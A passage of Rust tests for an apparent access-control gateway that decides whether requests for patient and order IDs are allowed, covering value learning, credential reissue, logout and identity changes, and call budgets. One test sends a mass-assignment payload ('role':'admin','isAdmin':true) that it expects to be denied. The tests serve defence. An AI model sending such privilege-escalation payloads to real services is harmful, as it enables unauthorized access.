        holder.join().unwrap();

        confirm_from(&judge, &free, "dave", "10.0.0.4");
        let dave_id = judge.session_key(free.name(), "dave");
        assert_eq!(judge.session_count(), SESSIONS_MAX);
        {
            let free_entry = judge.site(free.name());
            let guard = free_entry.lock();
            assert!(guard.store.contains(&bob_id, 50_000));
            assert!(guard.store.contains(&carol_id, 50_000));
            assert!(guard.store.contains(&dave_id, 50_000));
        }
    }

    #[tokio::test]
    async fn probe_e15_search_by_id_then_open() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let search = judge
            .judge(
                &site,
                &get(
                    "/api/orders/search",
                    Some("q=20261113001"),
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        assert!(search.forward);
        let observed = judge.observe(
            &site,
            &answered(
                &search,
                "/api/orders/search",
                br#"{"results":[{"id":"20261113001","title":"mine"}]}"#,
                "alice",
            ),
        );
        assert!(observed.new_values >= 1);
        fake.answer("DENY", "BENIGN");
        let opened = judge
            .judge(
                &site,
                &get("/api/orders/20261113001", None, Some("alice"), 2_000),
            )
            .await;
        assert!(opened.forward);
        assert_eq!(opened.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_reference_echoed_by_its_own_response_is_not_learned_but_a_later_response_is() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let first = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 1_000),
            )
            .await;
        assert!(first.forward);
        let echoed = judge.observe(
            &site,
            &answered(
                &first,
                "/api/patients/P-0000099",
                br#"{"id":"P-0000099"}"#,
                "alice",
            ),
        );
        assert_eq!(echoed.new_values, 0);
        fake.answer("DENY", "BENIGN");
        let still_unseen = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 700_000),
            )
            .await;
        assert!(!still_unseen.forward);
        assert_eq!(still_unseen.record.decision_path, DecisionPath::JevDeny);
        // Another request whose response shows the same value in an id field teaches the session.
        let list = judge
            .judge(&site, &get("/api/patients", None, Some("alice"), 701_000))
            .await;
        assert!(list.forward);
        let learned = judge.observe(
            &site,
            &answered(
                &list,
                "/api/patients",
                br#"{"items":[{"id":"P-0000099"}]}"#,
                "alice",
            ),
        );
        assert_eq!(learned.new_values, 1);
        let opened = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 702_000),
            )
            .await;
        assert!(opened.forward);
        assert_eq!(opened.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_path_reference_echoed_by_its_own_response_is_not_learned() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"allow_cache_minutes":0}"#);
        confirm(&judge, &site, "alice");
        let first = judge
            .judge(&site, &get("/api/patients/8", None, Some("alice"), 1_000))
            .await;
        assert!(first.forward);
        let observed = judge.observe(
            &site,
            &answered(&first, "/api/patients/8", br#"{"id":"8"}"#, "alice"),
        );
        assert_eq!(observed.new_values, 0);
        fake.answer("DENY", "BENIGN");
        let second = judge
            .judge(&site, &get("/api/patients/8", None, Some("alice"), 2_000))
            .await;
        assert!(!second.forward);
        assert_eq!(second.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_input_echoed_in_a_non_id_field_is_not_learned_unless_declared() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let plain = site(r#","mode":"enforce""#);
        confirm(&judge, &plain, "alice");
        let search = judge
            .judge(
                &plain,
                &get(
                    "/api/orders/search",
                    Some("q=20261113001"),
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        let observed = judge.observe(
            &plain,
            &answered(
                &search,
                "/api/orders/search",
                br#"{"query":"20261113001","note":"20261113001"}"#,
                "alice",
            ),
        );
        assert_eq!(observed.new_values, 0);
        fake.answer("DENY", "BENIGN");
        let blocked = judge
            .judge(
                &plain,
                &get("/api/orders/20261113001", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!blocked.forward);
        assert_eq!(blocked.record.decision_path, DecisionPath::JevDeny);

        // A field declared by `advanced.field_kinds` counts as an identifier in JSON responses.
        fake.answer("ALLOW", "BENIGN");
        let declared_site = site(
            r#","mode":"enforce","advanced":{"field_kinds":[{"field":"ref_tag","kind":"order"}]}"#,
        );
        confirm(&judge, &declared_site, "bob");
        let search2 = judge
            .judge(
                &declared_site,
                &get(
                    "/api/orders/search",
                    Some("q=20261113002"),
                    Some("bob"),
                    3_000,
                ),
            )
            .await;
        let learned = judge.observe(
            &declared_site,
            &answered(
                &search2,
                "/api/orders/search",
                br#"{"ref_tag":"20261113002"}"#,
                "bob",
            ),
        );
        assert_eq!(learned.new_values, 1);
        fake.answer("DENY", "BENIGN");
        let allowed = judge
            .judge(
                &declared_site,
                &get("/api/orders/20261113002", None, Some("bob"), 4_000),
            )
            .await;
        assert!(allowed.forward);
        assert_eq!(allowed.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn an_input_echoed_in_an_html_link_or_value_is_not_learned() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let search = judge
            .judge(
                &site,
                &get(
                    "/api/orders/search",
                    Some("q=20261113001"),
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        assert!(search.forward);
        let observed = judge.observe(
            &site,
            &Observation {
                content_type: Some("text/html; charset=utf-8"),
                ..answered(
                    &search,
                    "/api/orders/search",
                    br#"<a href="/api/orders/search?q=20261113001&page=2">next</a><input value="20261113001">"#,
                    "alice",
                )
            },
        );
        assert_eq!(observed.new_values, 1);
        assert!(
            judge
                .site(site.name())
                .lock()
                .store
                .existing(judge.session_key(site.name(), "alice"), 1_000)
                .unwrap()
                .lookup(&judge.key, "20261113001")
                .is_none(),
            "the input echoed in href query or input value must not be learned"
        );
        fake.answer("DENY", "BENIGN");
        let opened = judge
            .judge(
                &site,
                &get("/api/orders/20261113001", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!opened.forward);
        assert_eq!(opened.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_truncated_request_drops_composite_token_echoes_from_learning() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let search = judge
            .judge(
                &site,
                &xml_post(
                    "/api/search",
                    b"<q>aaaaaaaaaa/bbbbbbbbbb== user:42</q>",
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        assert!(search.forward);
        let observed = judge.observe(
            &site,
            &Observation {
                method: "POST",
                ..answered(
                    &search,
                    "/api/search",
                    br#"{"id":"aaaaaaaaaa/bbbbbbbbbb==","token":"user:42","other":"user:43","fresh_id":"P-0000077"}"#,
                    "alice",
                )
            },
        );
        // Only `user:43` (43 was not sent) and `P-0000077` are learned.
        assert_eq!(observed.new_values, 2);
        {
            let entry = judge.site(site.name());
            let mut inner = entry.lock();
            let session = inner
                .store
                .existing(judge.session_key(site.name(), "alice"), 1_000)
                .unwrap();
            assert!(
                session
                    .lookup(&judge.key, "aaaaaaaaaa/bbbbbbbbbb==")
                    .is_none()
            );
            assert!(session.lookup(&judge.key, "user:42").is_none());
            assert!(session.lookup(&judge.key, "user:43").is_some());
            assert!(session.lookup(&judge.key, "P-0000077").is_some());
        }
        let fresh = judge
            .judge(
                &site,
                &get("/api/patients/P-0000077", None, Some("alice"), 2_000),
            )
            .await;
        assert_eq!(fresh.record.decision_path, DecisionPath::FastAllow);
        fake.answer("DENY", "BENIGN");
        let echoed_user = judge
            .judge(
                &site,
                &get("/api/users/user:42", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!echoed_user.forward);
        assert_eq!(echoed_user.record.decision_path, DecisionPath::JevDeny);
    }

    #[tokio::test]
    async fn a_truncated_request_drops_composite_token_echoes_from_login_holding() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let baskets = basket_site();
        let long_left = "A".repeat(70);
        let long_right = "B".repeat(70);
        let long_composite = format!("{long_left}/{long_right}==");
        let xml_login =
            format!("<login>longaaaaaaaaaa/longbbbbbbbbbb== longuser:42 {long_composite}</login>");
        let login = judge
            .judge(
                &baskets,
                &xml_post("/login", xml_login.as_bytes(), None, 3_000),
            )
            .await;
        assert!(login.forward);
        let login_body = format!(
            r#"{{"id":"longaaaaaaaaaa/longbbbbbbbbbb==","token":"longuser:42","long":"{long_composite}","fresh":"fresh-value-00001"}}"#
        );
        let held = judge.observe(
            &baskets,
            &Observation {
                sent: &login.sent,
                typed: &login.typed,
                echo: &login.echo,
                skip_learning: login.skip_learning,
                password: login.password,
                delivery: Delivery::Answer,
                ..json_login(login_body.as_bytes(), "10.0.0.1", 3_001)
            },
        );
        assert_eq!(
            held.pending_values,
            Some(1),
            "only the non-echoed fresh candidate is held"
        );
        for rejected in [
            "longaaaaaaaaaa/longbbbbbbbbbb==",
            "longuser:42",
            long_composite.as_str(),
        ] {
            let attempt = judge
                .judge(&baskets, &get("/api/home", None, Some(rejected), 3_002))
                .await;
            assert_eq!(
                attempt.record.trace.session.and_then(|s| s.login_unbound),
                Some(LoginUnbound::Unmatched)
            );
        }
        let bound = judge
            .judge(
                &baskets,
                &get("/api/home", None, Some("fresh-value-00001"), 3_003),
            )
            .await;
        assert_eq!(
            bound
                .record
                .trace
                .session
                .and_then(|s| s.login_request_id)
                .as_deref(),
            Some(RID)
        );
    }

    #[tokio::test]
    async fn probe_e2_mass_assignment_privilege_keys_reach_jev_as_privilege() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    method: "PATCH",
                    content_type: Some("application/json"),
                    body: br#"{"role":"admin","isAdmin":true}"#,
                    ..get("/api/profile", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert_ne!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
        let sent = fake.sent();
        let values = sent_values(&sent[0]);
        assert_eq!(values.len(), 2);
        assert!(values.iter().any(|item| {
            item["at"] == "body.role" && item["value"] == "admin" && item["kind"] == "privilege"
        }));
        assert!(values.iter().any(|item| {
            item["at"] == "body.isAdmin" && item["value"] == "true" && item["kind"] == "privilege"
        }));
    }

    #[tokio::test]
    async fn ordinary_json_booleans_keep_their_fast_allow_path_and_zero_calls() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    method: "PATCH",
                    content_type: Some("application/json"),
                    body: br#"{"completed":true,"title":"x"}"#,
                    ..get("/api/profile", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        let completed = verdict
            .record
            .trace
            .values
            .iter()
            .find(|item| item.at == "body.completed")
            .unwrap();
        assert_eq!(
            (
                completed.value.as_str(),
                completed.inert,
                completed.kind.as_str()
            ),
            ("true", true, "input")
        );
    }

    // Credential reissue (docs/01 section 1.2).

    /// The credential a session starts with, and the one the origin reissues it as. Both are
    /// longer than `LOGIN_CREDENTIAL_CHARS`.
    const OLD: &str = "alice-session-0000-aaaa";
    const NEW: &str = "alice-session-0000-bbbb";

    /// The origin's answer to `old` on `path` that sets `new` as the session credential.
    fn reissue<'a>(old: &'a str, new: &'a str, path: &'a str, status: u16) -> Observation<'a> {
        Observation {
            issued_credential: Some(new),
            path,
            status,
            body: br#"{"ok":"yes"}"#,
            ..list_response(old, 2_000)
        }
    }

    /// A judge, its fake Jev and an enforcing site whose session `OLD` has seen patients 7 and 9.
    fn rotating() -> (FakeJev, Judge<FakeJev>, SiteSpec) {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response(OLD, 0));
        (fake, judge, site)
    }

    #[tokio::test]
    async fn a_reissued_credential_continues_the_session() {
        let (fake, judge, site) = rotating();
        let before = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 1_000))
            .await;
        assert_eq!(before.record.decision_path, DecisionPath::FastAllow);
        let summary = judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        assert_eq!(summary.fresh, None);
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
            .await;
        assert!(after.forward);
        assert_eq!(after.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        assert_eq!(after.record.session, before.record.session);
        assert!(!after.record.session.is_empty());
        assert_eq!(judge.session_count(), 1);
    }

    /// A value learned from a path that carried the old credential is shown, after the reissue and
    /// from the alias, without it: the session holds only a digest of each credential, so the
    /// text has to be made without it when it is learned.
    #[tokio::test]
    async fn a_credential_in_a_learned_path_is_not_shown_through_its_alias() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let path = format!("/share/{OLD}");
        judge.observe(
            &site,
            &Observation {
                path: &path,
                ..list_response(OLD, 0)
            },
        );
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        fake.answer("ALLOW", "BENIGN");
        // 7 was shown by the path above; 8 never was, so the request goes to Jev with 7's sources.
        let verdict = judge
            .judge(&site, &get("/api/patients/7/8", None, Some(NEW), 3_000))
            .await;
        let record = serde_json::to_string(&verdict.record).unwrap();
        assert!(!record.contains(OLD), "{record}");
        assert!(
            record.contains("<redacted>"),
            "the sighting is still shown: {record}"
        );
        let sent = fake.sent();
        assert!(!sent.is_empty(), "the request reached Jev");
        for body in &sent {
            assert!(!body.contains(OLD), "{body}");
        }
    }

    /// The seventeenth alias pushes the oldest one out. When the response that issues it answers
    /// a request sent under that oldest alias, what it showed is still learned.
    #[tokio::test]
    async fn a_full_alias_list_still_learns_from_the_response_that_pushes_one_out() {
        let (fake, judge, site) = rotating();
        let alias = |index: usize| format!("alice-session-0000-{index:04}");
        for index in 1..=16 {
            let issued = alias(index);
            let summary = judge.observe(&site, &reissue(OLD, &issued, "/api/ping", 200));
            assert_eq!(summary.fresh, None, "{index}");
        }
        let (oldest, newest) = (alias(1), alias(17));
        let summary = judge.observe(
            &site,
            &Observation {
                body: br#"{"items":[{"id":"55","name":"C"}]}"#,
                ..reissue(&oldest, &newest, "/api/patients", 200)
            },
        );
        assert_eq!(summary.fresh, None);
        assert_eq!(judge.session_count(), 1);
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/55", None, Some(&newest), 3_000))
            .await;
        assert!(after.forward);
        assert_eq!(after.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn the_old_credential_still_reaches_the_session() {
        let (fake, judge, site) = rotating();
        let before = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 1_000))
            .await;
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        let again = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 3_000))
            .await;
        assert_eq!(again.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(again.record.session, before.record.session);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn continued_is_written_once_for_a_new_alias() {
        let (_fake, judge, site) = rotating();
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        let continued = |verdict: &Judgement| {
            verdict
                .record
                .trace
                .session
                .as_ref()
                .and_then(|session| session.continued)
        };
        let old = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 3_000))
            .await;
        assert_eq!(continued(&old), None, "the credential that set it up");
        let first = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_100))
            .await;
        assert_eq!(continued(&first), Some(Continued::Issued));
        let second = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_200))
            .await;
        assert_eq!(continued(&second), None);
    }

    #[tokio::test]
    async fn a_reissue_does_not_write_an_issued_session() {
        let (_fake, judge, site) = rotating();
        let summary = judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        assert_eq!(summary.issued_session, None);
        // A credential that is a session of its own is still written as before.
        let other = judge.observe(
            &site,
            &Observation {
                issued_credential: Some("bob-session-0000-cccc"),
                ..list_response("bob-session-0000-dddd", 2_500)
            },
        );
        assert!(other.issued_session.is_some());
    }

    #[tokio::test]
    async fn a_redirect_that_reissues_continues_too() {
        let (fake, judge, site) = rotating();
        let summary = judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 302));
        assert_eq!(summary.fresh, None);
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
            .await;
        assert_eq!(after.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(judge.session_count(), 1);
    }

    #[tokio::test]
    async fn a_short_reissued_value_starts_its_own_session() {
        let (fake, judge, site) = rotating();
        judge.observe(&site, &reissue(OLD, "alice2", "/api/ping", 200));
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice2"), 3_000))
            .await;
        assert_ne!(after.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_reissue_after_a_password_request_starts_over() {
        let requests: [(&str, Option<&str>, &str, &[u8]); 3] = [
            (
                "POST",
                Some("application/json"),
                "",
                br#"{"password":"x1y2z3w4"}"#,
            ),
            (
                "POST",
                Some("application/x-www-form-urlencoded"),
                "",
                b"user=alice&passwd=x1y2z3w4",
            ),
            ("POST", None, "pwd=x1y2z3w4", b""),
        ];
        for (method, content_type, query, body) in requests {
            let (fake, judge, site) = rotating();
            fake.answer("ALLOW", "BENIGN");
            let login = judge
                .judge(
                    &site,
                    &RequestFacts {
                        method,
                        content_type,
                        body,
                        query: (!query.is_empty()).then_some(query),
                        ..get("/api/profile", None, Some(OLD), 1_000)
                    },
                )
                .await;
            assert!(login.forward, "{body:?}");
            assert!(login.password, "{body:?}");
            let summary = judge.observe(
                &site,
                &Observation {
                    password: login.password,
                    delivery: Delivery::Answer,
                    ..reissue(OLD, NEW, "/api/profile", 200)
                },
            );
            assert_eq!(summary.fresh, Some(Fresh::Login), "{body:?}");
            fake.answer("DENY", "BENIGN");
            let calls = fake.calls();
            let after = judge
                .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
                .await;
            assert_ne!(after.record.decision_path, DecisionPath::FastAllow);
            assert_eq!(fake.calls(), calls + 1, "{body:?}");
        }
    }

    #[tokio::test]
    async fn a_reissue_after_an_unread_request_starts_over() {
        let (fake, judge, site) = rotating();
        let summary = judge.observe(
            &site,
            &Observation {
                // The edge hands the judge `password: true` when the request's values were not
                // all read.
                password: true,
                delivery: Delivery::Answer,
                ..reissue(OLD, NEW, "/api/ping", 200)
            },
        );
        assert_eq!(summary.fresh, Some(Fresh::Login));
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
            .await;
        assert_ne!(after.record.decision_path, DecisionPath::FastAllow);
    }

    #[test]
    fn a_truncated_request_may_carry_a_password() {
        let mut extracted = ExtractedRequest::default();
        assert!(!carries_password(&extracted));
        extracted.truncated = true;
        assert!(carries_password(&extracted));
    }

    #[test]
    fn logout_paths_are_told_by_their_last_segment() {
        for path in [
            "/logout",
            "/api/auth/sign-out",
            "/Account/LogOff",
            "/users/sign_out",
            "/logout.php",
            "/api/logout/",
            "/signoff",
        ] {
            assert!(is_logout_path(path), "{path}");
        }
        for path in [
            "/api/blogout",
            "/api/logouts/7",
            "/logout/7",
            "/api/patients",
            "/",
            "",
        ] {
            assert!(!is_logout_path(path), "{path}");
        }
    }

    #[tokio::test]
    async fn a_reissue_on_a_logout_path_starts_over() {
        for path in [
            "/logout",
            "/api/auth/sign-out",
            "/Account/LogOff",
            "/users/sign_out",
            "/logout.php",
        ] {
            let (fake, judge, site) = rotating();
            let summary = judge.observe(&site, &reissue(OLD, NEW, path, 200));
            assert_eq!(summary.fresh, Some(Fresh::Logout), "{path}");
            fake.answer("DENY", "BENIGN");
            let after = judge
                .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
                .await;
            assert_ne!(
                after.record.decision_path,
                DecisionPath::FastAllow,
                "{path}"
            );
        }
        for path in ["/api/blogout", "/api/logouts/7"] {
            let (_fake, judge, site) = rotating();
            let summary = judge.observe(&site, &reissue(OLD, NEW, path, 200));
            assert_eq!(summary.fresh, None, "{path}");
            let after = judge
                .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
                .await;
            assert_eq!(
                after.record.decision_path,
                DecisionPath::FastAllow,
                "{path}"
            );
        }
    }

    #[tokio::test]
    async fn a_reissued_token_for_another_subject_starts_over() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let one = crate::subject::tests::token(r#"{"sub":"u1","iat":1}"#);
        let same = crate::subject::tests::token(r#"{"sub":"u1","iat":2}"#);
        let other = crate::subject::tests::token(r#"{"sub":"u2","iat":3}"#);
        judge.observe(&site, &list_response(&one, 0));
        let renewed = judge.observe(&site, &reissue(&one, &same, "/api/ping", 200));
        assert_eq!(renewed.fresh, None);
        let switched = judge.observe(&site, &reissue(&one, &other, "/api/ping", 200));
        assert_eq!(switched.fresh, Some(Fresh::Subject));
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(&other), 3_000))
            .await;
        assert_ne!(after.record.decision_path, DecisionPath::FastAllow);
        let kept = judge
            .judge(&site, &get("/api/patients/7", None, Some(&same), 3_100))
            .await;
        assert_eq!(kept.record.decision_path, DecisionPath::FastAllow);
    }

    /// An identity site whose session `OLD` is user DR-A, has seen patients 7 and 9, and was
    /// reissued as `NEW`.
    fn identified() -> (FakeJev, Judge<FakeJev>, SiteSpec) {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        judge.observe(
            &site,
            &home_for(OLD, br#"{"doctor":{"id":"DR-A"},"role":"Admin"}"#),
        );
        judge.observe(&site, &list_response(OLD, 500));
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        (fake, judge, site)
    }

    #[tokio::test]
    async fn another_user_under_the_same_credential_starts_over() {
        let (fake, judge, site) = identified();
        let summary = judge.observe(&site, &home_for(NEW, br#"{"doctor":{"id":"DR-B"}}"#));
        assert_eq!(summary.fresh, Some(Fresh::Identity));
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
            .await;
        assert_ne!(after.record.decision_path, DecisionPath::FastAllow);
        let tag = identity_of(&after.record).expect("the new user is declared");
        assert_eq!(tag.role, None);
        assert_eq!(judge.session_count(), 1);
    }

    #[tokio::test]
    async fn an_identity_change_drops_the_aliases_too() {
        let (fake, judge, site) = identified();
        judge.observe(&site, &home_for(NEW, br#"{"doctor":{"id":"DR-B"}}"#));
        fake.answer("DENY", "BENIGN");
        let old = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 3_000))
            .await;
        assert!(old.record.session.is_empty(), "OLD names no session now");
        assert_ne!(old.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn the_same_user_again_changes_nothing() {
        let (fake, judge, site) = identified();
        let again = judge.observe(&site, &home_for(NEW, br#"{"doctor":{"id":"DR-A"}}"#));
        assert_eq!(again.fresh, None);
        // The same user from another organization, and a value the request itself sent.
        let org = judge.observe(
            &site,
            &home_for(NEW, br#"{"doctor":{"id":"DR-A"},"org":"o2"}"#),
        );
        assert_eq!(org.fresh, None);
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 3_000))
            .await;
        assert_eq!(after.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(
            identity_of(&after.record)
                .and_then(|tag| tag.role)
                .as_deref(),
            Some("admin"),
            "an administrator stays one after a reissue"
        );
        assert_eq!(judge.session_count(), 1);
    }

    #[tokio::test]
    async fn a_value_issued_to_two_sessions_belongs_to_neither() {
        let (fake, judge, site) = rotating();
        let bob = "bob-session-0000-eeee";
        judge.observe(&site, &list_response(bob, 100));
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        let shared = judge.observe(&site, &reissue(bob, NEW, "/api/ping", 200));
        assert_eq!(shared.fresh, Some(Fresh::Shared));
        fake.answer("DENY", "BENIGN");
        let held = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
            .await;
        assert_ne!(held.record.decision_path, DecisionPath::FastAllow);
        let alice = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 3_100))
            .await;
        assert_eq!(alice.record.decision_path, DecisionPath::FastAllow);
        assert_ne!(held.record.session, alice.record.session);
    }

    #[tokio::test]
    async fn a_credential_with_its_own_session_is_not_taken_over() {
        let (fake, judge, site) = rotating();
        let bob = "bob-session-0000-eeee";
        judge.observe(&site, &list_response(bob, 100));
        let summary = judge.observe(&site, &reissue(OLD, bob, "/api/ping", 200));
        assert_eq!(summary.fresh, None);
        assert_eq!(judge.session_count(), 2);
        fake.answer("DENY", "BENIGN");
        let alice = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 3_000))
            .await;
        let theirs = judge
            .judge(&site, &get("/api/patients/7", None, Some(bob), 3_100))
            .await;
        assert_ne!(alice.record.session, theirs.record.session);
    }

    #[tokio::test]
    async fn an_unrecognized_credential_gains_no_alias() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        // The origin never answered an entry to `OLD`, so no session exists to continue.
        judge.observe(
            &site,
            &Observation {
                body: br#"{"ok":"yes"}"#,
                path: "/api/ping",
                issued_credential: Some(NEW),
                ..list_response(OLD, 0)
            },
        );
        // What it issued is a session of its own, as before (docs/01 section 1.2, rule S1): it is
        // not a key of a session of `OLD`, which has none.
        assert_eq!(judge.session_count(), 1);
        fake.answer("DENY", "BENIGN");
        let old = judge
            .judge(&site, &get("/api/patients/7", None, Some(OLD), 1_000))
            .await;
        assert!(old.record.session.is_empty());
        let new = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 1_100))
            .await;
        assert!(!new.record.session.is_empty());
        assert_eq!(new.record.trace.session.and_then(|s| s.continued), None);
    }

    #[tokio::test]
    async fn a_would_block_response_reissues_nothing() {
        let (fake, judge, site) = rotating();
        judge.observe(
            &site,
            &Observation {
                would_block: true,
                ..reissue(OLD, NEW, "/api/ping", 200)
            },
        );
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &get("/api/patients/7", None, Some(NEW), 3_000))
            .await;
        assert_ne!(after.record.decision_path, DecisionPath::FastAllow);
    }

    #[tokio::test]
    async fn aliases_share_one_call_budget() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":2}"#);
        judge.observe(&site, &list_response(OLD, 0));
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        for (index, credential) in [OLD, NEW].into_iter().enumerate() {
            let query = format!("q=v{index}x");
            let verdict = judge
                .judge(
                    &site,
                    &get("/api/search", Some(&query), Some(credential), 3_000),
                )
                .await;
            assert!(verdict.forward, "{credential}");
        }
        let over = judge
            .judge(
                &site,
                &get("/api/search", Some("q=over1x"), Some(OLD), 4_000),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(
            over.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_alias_on_one_site_and_an_own_session_on_another_spend_one_budget() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":2}"#);
        let clinic = SiteSpec::from_json(
            r#"{"name":"clinic","hosts":["clinic.test"],"origin":"http://o:2","session":{"cookie":"SID"},
               "entries":["/login","/api/home"],"mode":"enforce","advanced":{"session_calls_per_minute":2}}"#,
        )
        .unwrap();
        // NEW is an alias of OLD's session on emr, and founds a session of its own on clinic.
        judge.observe(&emr, &list_response(OLD, 0));
        judge.observe(&emr, &reissue(OLD, NEW, "/api/ping", 200));
        confirm(&judge, &clinic, NEW);
        for query in ["q=a0x", "q=a1x"] {
            let verdict = judge
                .judge(&emr, &get("/api/search", Some(query), Some(NEW), 3_000))
                .await;
            assert!(verdict.forward, "{query}");
        }
        let over = judge
            .judge(
                &clinic,
                &get("/api/search", Some("q=b0x"), Some(NEW), 4_000),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(
            over.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_alias_reuses_a_cached_allow() {
        let (fake, judge, site) = rotating();
        judge.observe(&site, &reissue(OLD, NEW, "/api/ping", 200));
        fake.answer("ALLOW", "BENIGN");
        let first = judge
            .judge(
                &site,
                &get("/api/search", Some("q=once1x"), Some(OLD), 3_000),
            )
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let second = judge
            .judge(
                &site,
